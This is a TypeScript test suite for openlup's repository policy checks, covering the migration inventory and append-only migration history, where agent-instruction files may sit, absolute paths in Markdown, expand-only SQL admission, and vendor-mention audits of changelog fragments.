      const seamLines: string[] = [];
      expect(selfCheckVerdict(root, (line) => seamLines.push(line))).toBe(false);
      expect(seamLines.join("\n")).toContain("unresolved conditional seam");

      // Rejects invalid options on selfCheckCommand.
      expect(() => selfCheckCommand(root, ["--self-check", "--docs-update"], () => undefined)).toThrow(/unknown or repeated documentation option --docs-update/);
      expect(() => selfCheckCommand(root, ["--self-check", "--docs-base"], () => undefined)).toThrow(/missing value for --docs-base/);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});


describe("committed managed migration inventory", () => {
  function fixture(files: Record<string, string>, check: (directory: string) => void) {
    const scratch = join(ROOT, ".context/scratch");
    mkdirSync(scratch, { recursive: true });
    const directory = mkdtempSync(join(scratch, "migration-inventory-test-"));
    const git = (...args: string[]) => execFileSync("git", args, { cwd: directory, stdio: "pipe" });
    try {
      git("init", "--quiet");
      mkdirSync(join(directory, "supabase/migrations"), { recursive: true });
      for (const [name, bytes] of Object.entries(files)) writeFileSync(join(directory, "supabase/migrations", name), bytes);
      git("add", "supabase/migrations");
      git("-c", "user.name=Bartłomiej Roszkowski", "-c", "user.email=dev@openlup.com", "commit", "--quiet", "-s", "-m", "Synthetic migration inventory fixture");
      check(directory);
    } finally { rmSync(directory, { recursive: true, force: true }); }
  }
  const baseline = "00000000000000_platform_schema_baseline.sql";
  const forward = "20260927090000_forward.sql";
  const chain = { [baseline]: "SELECT 1;\n", [forward]: "SELECT 2;\n" };
  it("uses exactly the committed baseline and ordered forward bytes", () => {
    fixture(chain, directory => expect(readManagedMigrationChain(directory)).toEqual([
      { name: baseline, contents: chain[baseline] }, { name: forward, contents: chain[forward] },
    ]));
  });
  it("refuses duplicate committed versions before replay", () => {
    fixture({ ...chain, "20260927090000_duplicate.sql": "SELECT 3;" }, directory => {
      expect(() => readManagedMigrationChain(directory)).toThrow(/duplicate managed migration version/);
    });
  });
  it.each(["missing", "modified", "untracked", "symlink", "executable"])("refuses a %s working migration", variant => {
    fixture(chain, directory => {
      const path = join(directory, "supabase/migrations", forward);
      if (variant === "missing" || variant === "symlink") unlinkSync(path);
      if (variant === "modified") writeFileSync(path, "SELECT 99;");
      if (variant === "executable") chmodSync(path, 0o755);
      if (variant === "untracked") writeFileSync(join(directory, "supabase/migrations/20260928000000_extra.sql"), "SELECT 3;");
      if (variant === "symlink") symlinkSync(baseline, path);
      expect(() => readManagedMigrationChain(directory)).toThrow(/managed migration/);
    });
  });
  it("refuses malformed committed identities", () => {
    fixture({ [baseline]: "SELECT 1;", "invalid.sql": "SELECT 2;" }, directory => {
      expect(() => readManagedMigrationChain(directory)).toThrow(/invalid committed managed migration identity/);
    });
  });
});

describe("agent guidance placement", () => {
  const kitTemplate = "docs/platform/adopter-kit/dependabot.template.yml";
  function kit(patterns: string[]): string {
    const root = mkdtempSync(join(tmpdir(), "agent-guidance-"));
    mkdirSync(join(root, "docs", "platform", "adopter-kit"), { recursive: true });
    mkdirSync(join(root, "packages", "core"), { recursive: true });
    mkdirSync(join(root, "packages", "ui"), { recursive: true });
    writeFileSync(join(root, kitTemplate), `groups:\n  openlup:\n    patterns:\n${patterns.map((pattern) => `      - "${pattern}"\n`).join("")}`);
    writeFileSync(join(root, "packages", "core", "package.json"), JSON.stringify({ name: "@openlup/core" }));
    writeFileSync(join(root, "packages", "ui", "package.json"), JSON.stringify({ name: "@openlup/ui", private: true }));
    return root;
  }
  const base = ["AGENTS.md", "packages/core/AGENTS.md", "packages/core/package.json", "packages/ui/package.json", kitTemplate, ".cursor/rules/style.mdc"];

  it("accepts guides at the repository root and package roots, and a covering kit template", () => {
    const root = kit(["@openlup/*"]);
    try { expect(() => assertAgentGuidancePlacement(root, base)).not.toThrow(); } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("accepts this repository's tracked files and its real adopter kit", () => {
    const tracked = execFileSync("git", ["ls-files", "-z"], { cwd: ROOT, encoding: "utf8" }).split("\0").filter(Boolean);
    expect(tracked).toContain(kitTemplate);
    expect(() => assertAgentGuidancePlacement(ROOT, tracked)).not.toThrow();
  });

  it("refuses an instruction file below the root or a package root, including an auto-loaded kit name", () => {
    const root = kit(["@openlup/*"]);
    try {
      for (const path of ["docs/platform/adopter-kit/AGENTS.md", "src/CLAUDE.md", "packages/core/docs/GEMINI.md", "src/.cursor/rules/x.mdc"]) {
        expect(() => assertAgentGuidancePlacement(root, [...base, path])).toThrow(`${path}: an agent-instruction file may sit only at the repository root or a package root`);
      }
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("refuses a kit dependency template that misses a published package or is absent", () => {
    const narrow = kit(["@openlup/ui"]);
    try {
      expect(() => assertAgentGuidancePlacement(narrow, base)).toThrow("no group pattern covers published package @openlup/core");
      rmSync(join(narrow, kitTemplate));
      expect(() => assertAgentGuidancePlacement(narrow, base)).toThrow("the adopter kit's dependency template is missing");
    } finally { rmSync(narrow, { recursive: true, force: true }); }
  });
});


describe("absolute filesystem paths in tracked Markdown", () => {
  function tree(files: Record<string, string>): string {
    const root = mkdtempSync(join(tmpdir(), "openlup-absolute-paths-"));
    for (const [path, contents] of Object.entries(files)) {
      mkdirSync(dirname(join(root, path)), { recursive: true });
      writeFileSync(join(root, path), contents);
    }
    return root;
  }

  it("accepts this repository's tracked Markdown", () => {
    const tracked = execFileSync("git", ["ls-files", "-z"], { cwd: ROOT, encoding: "utf8" }).split("\0").filter(Boolean);
    expect(() => assertNoAbsoluteFilesystemPaths(ROOT, tracked)).not.toThrow();
  });

  it.each([
    ["a macOS home", "Remove `/Users/someone/scratch` later.", "/Users/someone"],
    ["a macOS file URL", "Open file:///Users/someone/store.", "file:///Users/someone"],
    ["a Linux file URL", "Open file:///home/someone/store.", "file:///home/someone"],
    ["a forward-slash Windows home", "Open C:/Users/someone/store.", "C:/Users/someone"],
    ["a Linux home", "Logs live in /home/runner/work.", "/home/runner"],
    ["a Windows home", "Open C:\\Users\\someone\\openlup first.", "C:\\Users\\someone"],
  ])("refuses %s in Markdown", (_name, line, found) => {
    const root = tree({ "docs/page.md": `# Page\n\n${line}\n` });
    try {
      expect(() => assertNoAbsoluteFilesystemPaths(root, ["docs/page.md"])).toThrow(`docs/page.md: absolute filesystem path ${found}`);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  it("ignores URLs, relative paths and non-Markdown files", () => {
    const root = tree({
      "docs/page.md": "See https://example.invalid/Users/someone and ./home/readme and ~/home/x.\nScratch in /tmp/proof and /private/tmp/proof, and D:\\data stay evidence.\n",
      "scripts/tool.ts": "const path = \"/Users/someone/project\";\n",
    });
    try {
      expect(() => assertNoAbsoluteFilesystemPaths(root, ["docs/page.md", "scripts/tool.ts"])).not.toThrow();
    } finally { rmSync(root, { recursive: true, force: true }); }
  });
});

describe("operator invitation expand-only admission", () => {
  it("admits the complete direct invitation forward through the existing predicate", () => {
    const sql = readFileSync(new URL("../db/platform/migrations/20261018120000_identity_operator_invitations.sql", import.meta.url), "utf8");
    expect(isExpandOnlyPlatformForward(sql)).toBe(true);
  });
});

it("admits the operator challenge forward and refuses executable or privilege additions", () => {
  const sql = readFileSync(join(ROOT, "db/platform/migrations/20261018180000_identity_operator_challenges.sql"), "utf8");
  expect(isExpandOnlyPlatformForward(sql)).toBe(true);
  for (const addition of ["CREATE FUNCTION public.bad() RETURNS int LANGUAGE SQL AS 'SELECT 1';", "CREATE TRIGGER bad AFTER INSERT ON public.operator_identity_challenges EXECUTE FUNCTION bad();", "CREATE POLICY bad ON public.operator_identity_challenges USING (true);", "GRANT SELECT ON public.operator_identity_challenges TO public;"]) {
    expect(isExpandOnlyPlatformForward(sql + addition)).toBe(false);
  }
});

it("admits only the closed non-executable catalogue documentation skeleton", () => {
  const base = "packages/core/docs/guide/how-to/extend/catalogue-pack-skeleton/";
  for (const file of ["catalogue.json", "catalogue.ts", "pack.ts", "fixtures.ts"]) {
    expect(validateGuidePage(base + file, "sample\n", "100644")).toBe("sample\n");
    expect(() => validateGuidePage(base + file, "sample", "100755")).toThrow();
    expect(() => validateGuidePage(base + file, "<<<<<<< conflict", "100644")).toThrow();
  }
  for (const file of ["registry.ts", "tsconfig.json", "extra.ts", "install.mjs", "nested/pack.ts", "../pack.ts"]) expect(() => validateGuidePage(base + file, "sample", "100644")).toThrow();
  expect(() => validateGuidePage("packages/core/docs/guide/other.ts", "sample", "100644")).toThrow();
});

describe("shift-left release-note fragment audit and bare-Node dependency boundary", () => {
  const providerName = ["st", "ri", "pe"].join("");
  const allowlistedSubpath = `\`@openlup/platform/payments/${providerName}\``;

  it("accepts this repository's tracked changelog fragments and simulated upgrade page", () => {
    const tracked = execFileSync("git", ["ls-files", "-z"], { cwd: ROOT, encoding: "utf8" }).split("\0").filter(Boolean);
    expect(() => assertChangelogFragmentsPackagedContent(ROOT, tracked)).not.toThrow();
    const audit = assertSimulatedUpgradePage(ROOT, { trackedPaths: tracked });
    if (previousCoreTag(ROOT)) {
      expect(audit).not.toBeNull();
      expect(audit!.bytes).toBeGreaterThan(0);
      expect(audit!.bytes).toBeLessThanOrEqual(audit!.maxBytes);
    } else {
      expect(audit).toBeNull();
    }
  });

  it("reports, without refusing, required-starter lines the prepared release would refuse (W2)", () => {
    const root = mkdtempSync(join(tmpdir(), "openlup-prepared-starter-"));
    try {
      const write = (path: string, text: string) => { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), text); };
      const git = (...args: string[]) => execFileSync("git", ["-c", "user.name=fixture", "-c", "user.email=fixture@example.invalid", "-c", "core.hooksPath=/dev/null", ...args], { cwd: root, encoding: "utf8" });
      const ownership = (owned: string[]) => JSON.stringify({ owned, managed: [], generated: [] });
      write("packages/core/package.json", JSON.stringify({ version: "1.4.0" }));
      write("examples/neutral-store/ownership.json", ownership(["owned/brand.ts", "owned/storefront-proof.json"]));
      for (const version of ["1.1.0", "1.4.0", "1.5.0"]) {
        write(`examples/neutral-store/release-inputs/openlup-core-v${version}/snapshot.json`, JSON.stringify({ version, files: { "ownership.json": ownership(["owned/brand.ts"]) } }));
      }
      // The file joined the starter after the prepared 1.5.0 snapshot, so the ordinary rule requires 1.6.0.
      write("packages/core/docs/guide/how-to/page.md", "# Page\n\nRequires starter 1.6.0 or later; check `.starter-origin.json`.\n\nEdit `owned/storefront-proof.json`.\n");
      git("init", "--quiet"); git("add", "--all"); git("commit", "--quiet", "-m", "fixture"); git("tag", "openlup-core-v1.4.0");
      const lines: string[] = [];
      reportPreparedRequiredStarter(root, (line) => lines.push(line));
      expect(lines).toEqual([]);
      write("packages/core/package.json", JSON.stringify({ version: "1.5.0" }));
      expect(() => reportPreparedRequiredStarter(root, (line) => lines.push(line))).not.toThrow();
      expect(lines[0]).toBe("- required-starter lines against prepared 1.5.0: 1 would refuse at release");
      expect(lines).toHaveLength(2);
      expect(lines[1]).toContain("docs/guide/how-to/page.md: ");
      expect(lines[1]).toContain("starter snapshot 1.5.0 lacks owned/storefront-proof.json");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("accepts allowlisted adapter subpaths and refuses unmasked vendor mentions in fragments", () => {
    const root = mkdtempSync(join(tmpdir(), "openlup-fragment-audit-"));
    try {
      const okPath = "packages/platform/changes/ok.md";
      const badPath = "packages/core/changes/bad.md";
      mkdirSync(dirname(join(root, okPath)), { recursive: true });
      mkdirSync(dirname(join(root, badPath)), { recursive: true });
      writeFileSync(join(root, okPath), `- Updated ${allowlistedSubpath} error handling.\n`);
      expect(() => assertChangelogFragmentsPackagedContent(root, [okPath])).not.toThrow();

      writeFileSync(join(root, badPath), `- Calls bare ${providerName} API directly.\n`);
      let message = "";
      try { assertChangelogFragmentsPackagedContent(root, [okPath, badPath]); } catch (error) { message = (error as Error).message; }
      expect(message).toContain(`${badPath}: downstream provider dependency`);
      expect(message).toContain("Fix: wrap approved adapter subpaths in inline code");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("refuses a tracked changelog fragment with unmasked vendor text during policyVerdict and selfCheckVerdict", () => {
    const root = mkdtempSync(join(tmpdir(), "openlup-fragment-policy-"));
    const digest = (contents: string) => `sha256-${createHash("sha256").update(contents).digest("hex")}`;
    try {
      const policy = `${JSON.stringify({ schemaVersion: 1, activePaths: ["README.md"], contracts: [{ id: "entrypoint", owners: ["README.md"] }] }, null, 2)}\n`;
      const baselinePath = "db/platform/migrations/00000000000000_platform_baseline.sql", baseline = "CREATE TABLE example(id integer);\n";
      const packageManifestPaths = PUBLIC_PACKAGE_EXECUTION_SURFACES.map(({ path }) => path);
      const fragmentPath = "packages/core/changes/leaked-vendor.md";
      const paths = [...new Set([
        baselinePath, "README.md", "docs/platform/README.md", "docs/platform/AGENT_GUIDE.md",
        "docs/platform/adopter-kit/dependabot.template.yml", "config/openlup-policy-registry.json",
        "config/openlup-publication-catalog.json", "config/openlup-source-release-contract.json",
        "config/platform-migration-manifest.json", "src/integrations/supabase/types.ts",
        "package-lock.json", "packages/core/package-lock.json", ...packageManifestPaths, ...PUBLIC_EXECUTION_ENTRYPOINTS,
      ])].sort();
      const catalogue = createPublicPublicationCatalog(paths.filter((path) => !isManifestPinnedSqlArea(path)).map((path) => ({ path, class: "public-output" })), []).contents;
      const manifest = JSON.stringify({
        name: "openlup",
        private: true,
        workspaces: ["packages/core", "packages/outbox", "packages/platform"],
        scripts: Object.fromEntries(PUBLIC_PACKAGE_COMMANDS.map(({ name, command }) => [name, command])),
      });
      const lock = "{}\n";
      const migration = JSON.stringify({ schemaVersion: 1, baseline: { file: baselinePath, sha256: digest(baseline).slice(7) }, forward: [], objectInventorySha256: digest("objects").slice(7) });
      const types = "export type Database = Record<string, any>;\n";
      const contract = createSourceReleaseContract({
        inventoryDigest: publicPublicationCatalogDigests(catalogue).inventoryDigest,
        classDigest: digest(JSON.stringify(paths)),
        packageDigest: digest(manifest),
        rootLockDigest: digest(lock),
        coreLockDigest: digest(lock),
        migrationManifestDigest: digest(migration),
        databaseTypesDigest: digest(types),
        policyRegistryDigest: digest(policy),
        publicationCatalogDigest: digest(catalogue),
      }).contents;
      const files = new Map([
        ["README.md", "# Public\n"],
        ["docs/platform/README.md", "[Guide](AGENT_GUIDE.md)\n"],
        ["docs/platform/AGENT_GUIDE.md", "# Guide\n"],
        ["docs/platform/adopter-kit/dependabot.template.yml", 'groups:\n  openlup:\n    patterns:\n      - "@openlup/*"\n'],
        ["package.json", manifest],
        ["package-lock.json", lock],
        ["packages/core/package-lock.json", lock],
        ["config/platform-migration-manifest.json", migration],
        ["src/integrations/supabase/types.ts", types],
        ["config/openlup-policy-registry.json", policy],
        ["config/openlup-publication-catalog.json", catalogue],
        ["config/openlup-source-release-contract.json", contract],
        [baselinePath, baseline],
        [fragmentPath, `- Mentions ${allowlistedSubpath} safely.\n`],
      ]);
      for (const [path, contents] of files) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), contents); }
      for (const path of PUBLIC_EXECUTION_ENTRYPOINTS) { mkdirSync(dirname(join(root, path)), { recursive: true }); writeFileSync(join(root, path), "public\n"); }
      for (const surface of PUBLIC_PACKAGE_EXECUTION_SURFACES) {
        if (surface.path === "package.json") continue;
        const source = readFileSync(join(ROOT, surface.path), "utf8");
        mkdirSync(dirname(join(root, surface.path)), { recursive: true });
        writeFileSync(join(root, surface.path), source);
      }
      execFileSync("git", ["init", "-q"], { cwd: root });
      execFileSync("git", ["add", "."], { cwd: root });

      expect(policyVerdict(root, () => undefined)).toBe(true);
      expect(selfCheckVerdict(root, () => undefined)).toBe(true);

      writeFileSync(join(root, fragmentPath), `- Mentions bare ${providerName} outside allowlist.\n`);
      expect(() => policyVerdict(root, () => undefined)).toThrow(`${fragmentPath}: downstream provider dependency`);
      expect(() => selfCheckVerdict(root, () => undefined)).toThrow(`${fragmentPath}: downstream provider dependency`);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it("keeps oss-published-tree-check.ts free of external node_modules imports for bare Node 24 CI self-check", () => {
    const visited = new Set<string>();
    const external: Array<{ file: string; specifier: string }> = [];
    const missingRelative: Array<{ file: string; specifier: string }> = [];
    const forbiddenRequire: Array<{ file: string; kind: string }> = [];
    const queue = [join(ROOT, "scripts/oss-published-tree-check.ts")];
    while (queue.length > 0) {
      const current = queue.pop()!;
      if (visited.has(current)) continue;
      visited.add(current);
      const rel = current.slice(ROOT.length + 1);
      const sourceFile = ts.createSourceFile(current, readFileSync(current, "utf8"), ts.ScriptTarget.Latest, true);
      const record = (specifier: string) => {
        if (!specifier || specifier.startsWith("node:")) return;
        if (specifier.startsWith(".")) {
          const target = resolve(dirname(current), specifier);
          if (!existsSync(target)) missingRelative.push({ file: rel, specifier });
          else if (!visited.has(target)) queue.push(target);
        } else {
          external.push({ file: rel, specifier });
        }
      };
      const visit = (node: ts.Node) => {
        if ((ts.isImportDeclaration(node) || ts.isExportDeclaration(node)) && node.moduleSpecifier && ts.isStringLiteral(node.moduleSpecifier)) {
          record(node.moduleSpecifier.text);
          if (ts.isImportDeclaration(node) && node.importClause?.namedBindings && ts.isNamedImports(node.importClause.namedBindings)) {
            for (const element of node.importClause.namedBindings.elements) {
              if ((element.propertyName?.text ?? element.name.text) === "createRequire") {
                forbiddenRequire.push({ file: rel, kind: "createRequire-import" });
              }
            }
          }
        } else if (ts.isCallExpression(node)) {
          if (node.expression.kind === ts.SyntaxKind.ImportKeyword && node.arguments[0] && ts.isStringLiteral(node.arguments[0])) {
            record(node.arguments[0].text);
          } else if (ts.isIdentifier(node.expression) && (node.expression.text === "require" || node.expression.text === "createRequire")) {
            forbiddenRequire.push({ file: rel, kind: node.expression.text });
          }
        }
        ts.forEachChild(node, visit);
      };
      visit(sourceFile);
    }
    expect(visited.size).toBeGreaterThan(10);
    expect(missingRelative).toEqual([]);
    expect(forbiddenRequire).toEqual([]);
    expect(external).toEqual([]);
  });

  it("permits deleting only the closed 9 unpublished post-1.4.0 migrations in assertAppendOnlyMigrationHistory and refuses edits or other deletions", async () => {
    const { UNPUBLISHED_POST_1_4_MIGRATION_REMOVAL_ALLOWLIST } = await import("./migrations/types.ts");
    const root = mkdtempSync(join(tmpdir(), "openlup-r0-allowlist-"));
    const git = (...args: string[]) => execFileSync("git", args, { cwd: root, encoding: "utf8" }).trim();
    const commit = (message: string) => {
      git("add", "-A");
      git("-c", "user.name=Test", "-c", "user.email=test@example.invalid", "commit", "-q", "-m", message);
      return git("rev-parse", "HEAD");
    };
    try {
      git("init", "-q");
      mkdirSync(join(root, "db/platform/migrations"), { recursive: true });
      mkdirSync(join(root, "config"), { recursive: true });
      for (const name of readdirSync(join(ROOT, "db/platform/migrations"))) {
        writeFileSync(join(root, "db/platform/migrations", name), readFileSync(join(ROOT, "db/platform/migrations", name)));
      }
      const manifestRaw = readFileSync(join(ROOT, "config/platform-migration-manifest.json"), "utf8");
      const baseManifest = JSON.parse(manifestRaw) as {
        forward: Array<{ file: string; sha256: string }>;
        qualified: { forward: Array<{ file: string; sha256: string }> };
        qualifiedAdmin: { forward: Array<{ file: string; sha256: string }> };
      };
      const addSynthetic = (list: Array<{ file: string; sha256: string }>, file: string, sha256: string) => {
        if (!list.some(entry => entry.file === file)) list.push({ file, sha256 });
      };
      const sortForward = (list: Array<{ file: string; sha256: string }>) => {
        const prefixEnd = list.findIndex(entry => entry.file.startsWith("db/platform/migrations/2026112916"));
        const prefix = prefixEnd < 0 ? list : list.slice(0, prefixEnd);
        const suffix = (prefixEnd < 0 ? [] : list.slice(prefixEnd)).sort((a, b) => (a.file < b.file ? -1 : a.file > b.file ? 1 : 0));
        return [...prefix, ...suffix];
      };
      for (const path of UNPUBLISHED_POST_1_4_MIGRATION_REMOVAL_ALLOWLIST) {
        const content = `-- synthetic allowlisted migration ${path}\n`;
        const digest = createHash("sha256").update(content).digest("hex");
        writeFileSync(join(root, path), content);
        addSynthetic(baseManifest.forward, path, digest);
        addSynthetic(baseManifest.qualified.forward, path, digest);
        addSynthetic(baseManifest.qualifiedAdmin.forward, path, digest);
      }
      baseManifest.forward = sortForward(baseManifest.forward);
      baseManifest.qualified.forward = sortForward(baseManifest.qualified.forward);
      baseManifest.qualifiedAdmin.forward = sortForward(baseManifest.qualifiedAdmin.forward);
      writeFileSync(join(root, "config/platform-migration-manifest.json"), JSON.stringify(baseManifest, null, 2) + "\n");
      const base = commit("base");

      // 1. Editing an allowlisted migration (instead of deleting it) is refused.
      const sampleAllowlisted = [...UNPUBLISHED_POST_1_4_MIGRATION_REMOVAL_ALLOWLIST][0]!;
      writeFileSync(join(root, sampleAllowlisted), readFileSync(join(root, sampleAllowlisted), "utf8") + "\n-- tampered\n");
      const editedHead = commit("edit allowlisted");
      expect(() => assertAppendOnlyMigrationHistory(root, base, editedHead))
        .toThrow(`migration history refuses an edit, deletion, mode change or unsupported addition: ${sampleAllowlisted}`);

      // Reset to base and delete all 9 allowlisted migrations + update manifest.
      git("reset", "--hard", "-q", base);
      for (const path of UNPUBLISHED_POST_1_4_MIGRATION_REMOVAL_ALLOWLIST) unlinkSync(join(root, path));
      writeFileSync(join(root, "config/platform-migration-manifest.json"), manifestRaw);
      const prunedHead = commit("prune 9 unpublished post-1.4.0 migrations");
      expect(assertAppendOnlyMigrationHistory(root, base, prunedHead)).toEqual([]);

      // 2. Deleting any non-allowlisted migration is still refused.
      const keptPath = "db/platform/migrations/20261129160006_catalog_price_core_sku_modes_v2.sql";
      unlinkSync(join(root, keptPath));
      const badHead = commit("delete non-allowlisted");
      expect(() => assertAppendOnlyMigrationHistory(root, prunedHead, badHead))
        .toThrow(`migration history refuses an edit, deletion, mode change or unsupported addition: ${keptPath}`);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });
});
